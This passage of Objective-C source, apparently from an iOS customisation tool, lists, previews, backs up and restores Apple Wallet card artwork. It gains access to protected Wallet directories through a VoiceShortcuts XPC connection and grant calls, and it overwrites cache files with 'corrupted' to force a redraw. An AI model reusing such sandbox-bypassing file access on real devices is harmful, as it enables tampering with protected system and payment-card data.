    NSMutableArray *snapshotErrors = [NSMutableArray array];
    NSString *preRestoreSnapshot = CreateArtSnapshot(pkpass, targetBackupDir, currentNames, snapshotErrors);
    if (currentNames.count && !preRestoreSnapshot) {
        [errors addObjectsFromArray:snapshotErrors];
        return @{ @"ok": @NO, @"stage": @"snapshot", @"errors": errors, @"log": log };
    }

    NSArray *files = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:sourceDir error:NULL] ?: @[];
    NSMutableDictionary *restored = [NSMutableDictionary dictionary];
    for (NSString *n in files) {
        if (!IsRegularArtFile(sourceDir, n)) continue;
        NSData *data = [NSData dataWithContentsOfFile:[sourceDir stringByAppendingPathComponent:n]];
        if (!data.length) {
            [errors addObject:[NSString stringWithFormat:@"read backup %@", n]];
            continue;
        }
        NSString *dst = [pkpass stringByAppendingPathComponent:n];
        NSString *tmp = [pkpass stringByAppendingPathComponent:[n stringByAppendingString:@".hotd0g.tmp"]];
        NSDictionary *w = hd_write_file(tmp, data);
        if (![w[@"ok"] boolValue]) {
            NSDictionary *direct = hd_write_file(dst, data);
            if ([direct[@"ok"] boolValue]) {
                restored[n] = @(data.length);
                continue;
            }
            [errors addObject:[NSString stringWithFormat:@"restore backup write %@ tmp=%@ direct=%@",
                               n, w[@"errnoValue"] ?: @"?", direct[@"errnoValue"] ?: @"?"]];
            continue;
        }
        NSDictionary *mv = RenamePath(tmp, dst);
        if (![mv[@"ok"] boolValue]) {
            [errors addObject:[NSString stringWithFormat:@"restore backup rename %@ errno=%@",
                               n, mv[@"errnoValue"] ?: @"?"]];
            hd_remove(tmp);
            continue;
        }
        restored[n] = @(data.length);
    }
    if (!restored.count)
        return @{ @"ok": @NO, @"stage": @"no-backup-files", @"sourceDir": sourceDir, @"log": log };

    for (NSString *n in restored) {
        NSDictionary *st = hd_status([pkpass stringByAppendingPathComponent:n]);
        unsigned long long expected = [restored[n] unsignedLongLongValue];
        unsigned long long actual = [st[@"size"] unsignedLongLongValue];
        if (![st[@"exists"] boolValue] || actual != expected) {
            [errors addObject:[NSString stringWithFormat:@"restore backup verify %@ size %llu != %llu",
                               n, actual, expected]];
        }
    }

    BOOL rolledBack = NO;
    if (errors.count && preRestoreSnapshot) {
        NSMutableArray *rollbackErrors = [NSMutableArray array];
        rolledBack = RestoreArtFromBackup(pkpass, preRestoreSnapshot, currentNames, rollbackErrors);
        [errors addObjectsFromArray:rollbackErrors];
    }
    if (errors.count == 0) {
        PruneSnapshots(targetBackupDir, 3);
        NSDictionary *meta = ReconPassMetadata(pkpass);
        NSDictionary *metaOut = @{
            @"cardID": targetCardID,
            @"name": meta[@"description"] ?: targetCardID,
            @"organization": meta[@"organizationName"] ?: @"",
            @"updatedAt": @([[NSDate date] timeIntervalSince1970]),
        };
        NSData *metaData = [NSJSONSerialization dataWithJSONObject:metaOut options:0 error:NULL];
        if (metaData.length) {
            [metaData writeToFile:[backupRoot stringByAppendingPathComponent:@"cardface-meta.json"]
                       atomically:YES];
        }
    }

    NSArray<NSString *> *cachePaths = @[
        [[WalletCardsRoot() stringByAppendingPathComponent:targetCardID] stringByAppendingString:@".cache"],
        [[WalletCardsRoot() stringByAppendingPathComponent:targetCardID] stringByAppendingString:@".pkcache"],
    ];
    for (NSString *cachePath in cachePaths) {
        if (![hd_status(cachePath)[@"isDir"] boolValue]) continue;
        if (![WalletGrant(cachePath, log)[@"ok"] boolValue]) continue;
        for (NSString *leaf in @[ @"FrontFace", @"Preview", @"PlaceHolder" ]) {
            NSString *p = [cachePath stringByAppendingPathComponent:leaf];
            if ([hd_status(p)[@"exists"] boolValue])
                hd_write_file(p, [@"corrupted" dataUsingEncoding:NSUTF8StringEncoding]);
        }
    }

    return @{ @"ok": @(errors.count == 0), @"stage": @"done",
              @"targetCardID": targetCardID,
              @"sourceDir": sourceDir,
              @"snapshot": snapshot ?: @"",
              @"previousSnapshot": preRestoreSnapshot ? preRestoreSnapshot.lastPathComponent : @"",
              @"previousSnapshotDir": preRestoreSnapshot ?: @"",
              @"rolledBack": @(rolledBack),
              @"restored": restored, @"errors": errors, @"log": log };
}

static NSDictionary *BackupInfoForCard(NSString *cardID) {
    NSString *dir = [WalletBackupRoot() stringByAppendingPathComponent:SafeToken(cardID)];
    NSArray *files = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:dir error:NULL] ?: @[];
    NSMutableArray *out = [NSMutableArray array];
    for (NSString *n in files) {
        if (!IsRegularArtFile(dir, n)) continue;
        NSDictionary *attrs = [[NSFileManager defaultManager]
                               attributesOfItemAtPath:[dir stringByAppendingPathComponent:n] error:NULL];
        NSNumber *size = attrs[NSFileSize] ?: @0;
        [out addObject:@{ @"name": n, @"size": size }];
    }
    return @{ @"hasBackup": @(out.count > 0), @"files": out, @"path": dir };
}

NSDictionary *hd_wallet_backup_info(NSString *cardID) {
    if (!cardID.length) return @{ @"ok": @NO, @"error": @"missing cardID" };
    NSMutableDictionary *out = [BackupInfoForCard(cardID) mutableCopy];
    out[@"ok"] = @YES;
    return out;
}

NSDictionary *hd_wallet_list_cards(void) {
    NSMutableArray *log = [NSMutableArray array];
    if (!gProxy) {
        NSDictionary *c = hd_connect();
        [log addObject:[NSString stringWithFormat:@"connect -> ok=%@ control=%@",
                        c[@"ok"], c[@"control"] ?: c[@"error"] ?: @""]];
        if (![c[@"ok"] boolValue])
            return @{ @"ok": @NO, @"stage": @"connect",
                      @"error": c[@"error"] ?: @"VoiceShortcuts XPC connect failed", @"log": log };
    }

    NSDictionary *pg = WalletGrant(@"/private/var/mobile/Library/Passes", log);
    if (![pg[@"ok"] boolValue])
        return @{ @"ok": @NO, @"stage": @"grant-passes",
                  @"error": pg[@"error"] ?: pg[@"detail"] ?: @"Passes grant failed", @"log": log };

    NSDictionary *cg = WalletGrant(WalletCardsRoot(), log);
    if (![cg[@"ok"] boolValue])
        return @{ @"ok": @NO, @"stage": @"grant-cards",
                  @"error": cg[@"error"] ?: cg[@"detail"] ?: @"Cards grant failed", @"log": log };

    NSDictionary *listing = hd_list(WalletCardsRoot());
    NSArray *entries = listing[@"entries"] ?: @[];
    NSMutableArray *cards = [NSMutableArray array];

    for (NSDictionary *e in entries) {
        if (![e[@"isDir"] boolValue]) continue;
        NSString *name = e[@"name"];
        if (![name hasSuffix:@".pkpass"]) continue;
        NSString *dir = e[@"path"];
        if (!dir.length) continue;
        NSString *cardID = [name stringByDeletingPathExtension];

        NSDictionary *meta = ReconPassMetadata(dir);
        NSDictionary *dl = hd_list(dir);
        NSMutableArray *art = [NSMutableArray array];
        for (NSDictionary *f in dl[@"entries"] ?: @[]) {
            NSString *n = f[@"name"];
            if (!n || [f[@"isDir"] boolValue]) continue;
            if ([n hasPrefix:@"cardBackgroundCombined"] ||
                [n hasPrefix:@"background"] ||
                [n hasPrefix:@"diffuse"] ||
                [n hasPrefix:@"strip"]) {
                [art addObject:n];
            }
        }
        BOOL hasCombined = [art containsObject:@"cardBackgroundCombined@2x.png"] ||
                           [art containsObject:@"cardBackgroundCombined@3x.png"] ||
                           [art containsObject:@"cardBackgroundCombined.pdf"];
        [art sortUsingSelector:@selector(localizedStandardCompare:)];

        NSString *cachePath = [[WalletCardsRoot() stringByAppendingPathComponent:cardID]
                               stringByAppendingString:@".cache"];
        NSDictionary *backup = BackupInfoForCard(cardID);
        NSMutableDictionary<NSString *, NSNumber *> *backupSizes = [NSMutableDictionary dictionary];
        for (NSDictionary *f in backup[@"files"] ?: @[]) {
            NSString *n = f[@"name"];
            if (n) backupSizes[n] = f[@"size"] ?: @0;
        }
        NSMutableDictionary<NSString *, NSNumber *> *currentSizes = [NSMutableDictionary dictionary];
        double lastModified = 0;
        for (NSDictionary *f in dl[@"entries"] ?: @[]) {
            NSString *n = f[@"name"];
            if (!n || [f[@"isDir"] boolValue]) continue;
            if ([art containsObject:n]) {
                currentSizes[n] = f[@"size"] ?: @0;
                lastModified = MAX(lastModified, [f[@"mtime"] doubleValue]);
            }
        }
        BOOL unchanged = backupSizes.count > 0 && currentSizes.count == backupSizes.count;
        if (unchanged) {
            for (NSString *n in currentSizes) {
                if (![backupSizes[n] isEqual:currentSizes[n]]) {
                    unchanged = NO;
                    break;
                }
            }
        }
        NSString *artState = backupSizes.count == 0 ? @"unknown"
                             : (unchanged ? @"original" : @"modified");

        [cards addObject:@{
            @"id": cardID,
            @"name": meta[@"description"] ?: cardID,
            @"organization": meta[@"organizationName"] ?: @"",
            @"passTypeIdentifier": meta[@"passTypeIdentifier"] ?: @"",
            @"artFiles": art,
            @"isModifiable": @(hasCombined),
            @"hasCache": @([hd_status(cachePath)[@"isDir"] boolValue]),
            @"hasBackup": backup[@"hasBackup"] ?: @NO,
            @"backupCount": @([(NSArray *)backup[@"files"] count]),
            @"artState": artState,
            @"lastModified": @(lastModified),
        }];
    }

    [cards sortUsingComparator:^NSComparisonResult(NSDictionary *a, NSDictionary *b) {
        return [a[@"name"] localizedStandardCompare:b[@"name"]];
    }];

    return @{ @"ok": @YES, @"cards": cards, @"log": log, @"count": @(cards.count) };
}

NSDictionary *hd_wallet_preview(NSString *cardID, BOOL highQuality) {
    if (!cardID.length) return @{ @"ok": @NO, @"error": @"missing cardID" };
    NSMutableArray *log = [NSMutableArray array];
    NSString *pkpass = [[WalletCardsRoot() stringByAppendingPathComponent:cardID]
                        stringByAppendingPathExtension:@"pkpass"];
    NSDictionary *pg = WalletGrant(pkpass, log);
    if (![pg[@"ok"] boolValue])
        return @{ @"ok": @NO, @"stage": @"grant", @"error": @"card grant failed", @"log": log };

    NSString *cache = [[WalletCardsRoot() stringByAppendingPathComponent:cardID]
                       stringByAppendingString:@".cache"];
    NSArray<NSString *> *candidates;
    if (highQuality) {
        candidates = @[
            [pkpass stringByAppendingPathComponent:@"cardBackgroundCombined@3x.png"],
            [pkpass stringByAppendingPathComponent:@"cardBackgroundCombined@2x.png"],
            [cache stringByAppendingPathComponent:@"FrontFace"],
            [cache stringByAppendingPathComponent:@"Preview"],
        ];
    } else {
        // Passbook's .cache/Preview is a binary plist (PKImage archive), not a
        // standalone image. Prefer the real PNG in the pass bundle for thumbnails.
        if ([hd_status(cache)[@"isDir"] boolValue]) WalletGrant(cache, log);
        candidates = @[
            [pkpass stringByAppendingPathComponent:@"cardBackgroundCombined@2x.png"],
            [pkpass stringByAppendingPathComponent:@"cardBackgroundCombined@3x.png"],
            [cache stringByAppendingPathComponent:@"FrontFace"],
            [cache stringByAppendingPathComponent:@"Preview"],
        ];
    }

    for (NSString *p in candidates) {
        if (![hd_status(p)[@"exists"] boolValue]) continue;
        NSDictionary *rd = ReadWholeFile(p, 16 * 1024 * 1024);
        NSData *data = rd[@"data"];
        if ([rd[@"ok"] boolValue] && data.length) {
            return @{ @"ok": @YES, @"data": data, @"source": [p lastPathComponent],
                      @"path": p, @"log": log };
        }
    }
    return @{ @"ok": @NO, @"stage": @"no-preview",
              @"error": @"no readable card art found", @"log": log };
}

static NSDictionary *ImagePixelSize(NSString *path) {
    NSDictionary *rd = ReadWholeFile(path, 20 * 1024 * 1024);
    if (![rd[@"ok"] boolValue]) return nil;
    NSData *data = rd[@"data"];
    if (!data.length) return nil;
    CGImageSourceRef src = CGImageSourceCreateWithData((__bridge CFDataRef)data, NULL);
    if (!src) return nil;
    NSDictionary *props = CFBridgingRelease(CGImageSourceCopyPropertiesAtIndex(src, 0, NULL));
    CFRelease(src);
    NSNumber *w = props[(NSString *)kCGImagePropertyPixelWidth];
    NSNumber *h = props[(NSString *)kCGImagePropertyPixelHeight];
    if (!w || !h || w.doubleValue < 32 || h.doubleValue < 32) return nil;
    return @{ @"width": w, @"height": h };
}

NSDictionary *hd_wallet_art_info(NSString *cardID) {
    if (!cardID.length) return @{ @"ok": @NO, @"error": @"missing cardID" };
    NSMutableArray *log = [NSMutableArray array];
    NSString *pkpass = [[WalletCardsRoot() stringByAppendingPathComponent:cardID]
                        stringByAppendingPathExtension:@"pkpass"];
    NSDictionary *pg = WalletGrant(pkpass, log);
    if (![pg[@"ok"] boolValue])
        return @{ @"ok": @NO, @"stage": @"grant", @"log": log };

    NSArray *twoNames = @[ @"cardBackgroundCombined@2x.png", @"background@2x.png",
                           @"diffuse@2x.png", @"strip@2x.png" ];
    NSArray *threeNames = @[ @"cardBackgroundCombined@3x.png", @"background@3x.png",
                             @"diffuse@3x.png", @"strip@3x.png" ];
    NSDictionary *two = nil, *three = nil;
    for (NSString *n in twoNames) {
        two = ImagePixelSize([pkpass stringByAppendingPathComponent:n]);
        if (two) break;
    }
    for (NSString *n in threeNames) {
        three = ImagePixelSize([pkpass stringByAppendingPathComponent:n]);
        if (three) break;
    }
    BOOL hasPDF = [hd_status([pkpass stringByAppendingPathComponent:@"cardBackgroundCombined.pdf"])[@"exists"] boolValue];
    return @{
        @"ok": @YES,
        @"twoX": two ?: @{},
        @"threeX": three ?: @{},
        @"has2x": @(two != nil),
        @"has3x": @(three != nil),
        @"hasPDF": @(hasPDF),
        @"log": log,
    };
}

NSString *hd_entitlement_value(NSString *key) {
    if (!key.length) return @"";
    static void *(*createTask)(CFAllocatorRef) = NULL;
    static CFTypeRef (*copyValue)(void *, CFStringRef, CFErrorRef *) = NULL;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        void *handle = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_LAZY);
        createTask = dlsym(handle ?: RTLD_DEFAULT, "SecTaskCreateFromSelf");
        copyValue = dlsym(handle ?: RTLD_DEFAULT, "SecTaskCopyValueForEntitlement");
    });
    if (!createTask || !copyValue) return @"";

    void *task = createTask(NULL);
    if (!task) return @"";
    CFTypeRef value = copyValue(task, (__bridge CFStringRef)key, NULL);
    CFRelease((CFTypeRef)task);
    if (!value) return @"";

    NSString *out = @"";
    if (CFGetTypeID(value) == CFStringGetTypeID()) {
        out = [NSString stringWithString:(__bridge NSString *)value];
    } else if (CFGetTypeID(value) == CFBooleanGetTypeID()) {
        out = CFBooleanGetValue((CFBooleanRef)value) ? @"true" : @"false";
    } else {
        out = [NSString stringWithFormat:@"%@", (__bridge id)value];
    }
    CFRelease(value);
    return out ?: @"";
}


